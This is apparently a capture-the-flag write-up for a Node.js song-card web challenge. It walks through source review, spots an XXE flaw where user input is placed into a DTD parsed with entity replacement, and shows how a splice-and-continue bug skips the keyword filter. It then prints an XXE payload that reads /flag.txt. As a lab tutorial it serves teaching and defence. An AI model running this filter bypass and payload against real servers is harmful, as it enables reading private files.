## Exploring the challenge : 
![](<1.png>)

first thing I registered with test email and I explored the dashboard and I found out I can create songs like that : 
![](<2.png>)

first thing that came to my mind to try XSS payload but the basic payload fails so I changed the way : 
![](<3.png>)

---
## Source Code Review

I headed towards the `.zip` file to review souce code :
```
web_xo_xo_exploit
    ├── build-docker.sh
    ├── Dockerfile
    ├── entrypoint.sh
    ├── flag.txt        // fake flag
    ├── index.js
    ├── package.json
    └── public

```

Now let's read `Configuration files`:
1. I read entrypoint.sh file :
```shell
#!/bin/sh
export JWT_SECRET=$(openssl rand -hex 32)
exec "$@"
```
and it means that JWT secret is randomly regenerated every boot `openssl rand -hex 32` , so we exclude JWT crack.

2. I read Dockerfile :
```Dockerfile
FROM node:18-slim

WORKDIR /app

COPY package*.json ./
RUN apt-get update -y && \
    apt-get install -y openssl
 
RUN npm install
COPY . .

RUN mv flag.txt /flag.txt

ENV OPENSSL_CONF=/dev/null

COPY entrypoint.sh /entrypoint.sh
RUN chmod +x /entrypoint.sh

ENV PORT=1337
EXPOSE $PORT

ENTRYPOINT ["/entrypoint.sh"]
CMD ["npm", "start"]
```
and it means that flag is moved out of the filesystem root `/flag.txt` , not left in the app dir and that ensures we can't get the flag.txt file exploiting any Static file server misconfiguration.

3. we keep reviewing the code in `index.js` file (the application logic): 

	In the `/createSongCards` endpoint we found and XML code that can lead to XXE vulnerability because :
		1. user input is placed directly inside a DTD (`<!ENTITY songName "${song.songName}">`) without escaping or validation.
		2. `replaceEntities: true` is what leads to an XXE  because it tells `libxmljs` to resolve entities (including external SYSTEM entities) that read files from disk. In default it is been false but here the writer wants us to ecploit it.
```js
const xml = `<?xml version="1.0" encoding="UTF-8"?>
                    <!DOCTYPE songCard [
                        <!ENTITY songName "${song.songName}">
                        <!ENTITY artist "${song.artist}">
                        <!ENTITY thoughts "${song.thoughts}">]>
                    <songCard>
                        <cardInfo>
                            <songName>&songName;</songName>
                            <artist>&artist;</artist>
                            <thoughts>&thoughts;</thoughts>
                            <createdAt>${new Date().toISOString()}</createdAt>
                        </cardInfo>
                        <metadata>
                            <version>1.0</version>
                            <format>XML</format>
                        </metadata>
                    </songCard>`;

const doc = libxmljs.parseXml(xml, { replaceEntities: true });

```

4. So the next step is to inject payload that leads to `/flag.txt` but we should know how to skip the sanitization of the input :
```js
const forbiddenPatterns = [
	/<!/i, /SYSTEM/i, /ENTITY/i, /DOCTYPE/i, /xmlns/i,
	/xsi:/i, /schemaLocation/i, /noNamespaceSchemaLocation/i
];
  
const sanitizeInput = (input) => {
	if (!input || typeof input !== 'string') {
	return false;
}
  
	for (const pattern of forbiddenPatterns) {
		if (pattern.test(input)) {
		return false;
		}
	}
		return true;
};
```

we found out that he sanitized the important keywords in XML like `<!`, `ENTITY`, `SYSTEM`,`DOCTYPE` and the `/i` in the end of all words means that makes the check case-insensitive so we can't bypass it by changing the letter case, so we should look for another way to inject our payload.

5. we found a trick in the code we can use:
```js
var songs = Array.from(req.body);

  

for (var i = 0; i < songs.length; i++) {
	const song = songs[i];
	  
	  
	if (!sanitizeInput(song.songName) || !sanitizeInput(song.artist) || !sanitizeInput(song.thoughts)) {
	return res.status(400).json({ error: 'Try harder lmao' });
	}
	  
	if (song.artist.toLowerCase().includes('drizzy') ||
	song.artist.toLowerCase().includes('drake')) {
	songs.splice(i, 1); // this is the trick
	continue;
	}
}
```

The code sanitized the input well but when if artist is equal to `drizzy` or `drake` he use `splice(i,1)` to remove it from the array and all elements shift left by one position in the array , but the trick is in `continue` because `i` is incremented by one whatever happens so the element after `drake` or `drizzy` not being sanitized because it shifted left by one position in the array and the index of it is being skipped.

---
## Exploit the vulnerability:

So the first song artist should be `drake` or  `drizzy` and inject out payload in the second song field as we know it will be skipped from sanitization , and the payload is : 
```
&xxe;"> <!ENTITY xxe SYSTEM "file:///flag.txt
```
so the DTD becomes:
```
<!ENTITY songName "&xxe;"> <!ENTITY xxe SYSTEM "file:///flag.txt">
```

And we got the flag: 
![](<4.png>)

---
## What I learned ? 
```
- We should make sure that there isn't logic bug in the code.
- We must be carefull using splice() function.
- User input shouldn't directly in DTD.
- replaceEntities shouldn't equal true because it is very dangerous as we said.
- Source Code Review is very exciting and require knowledge with a lot of things.
```


# At The end Thank you.
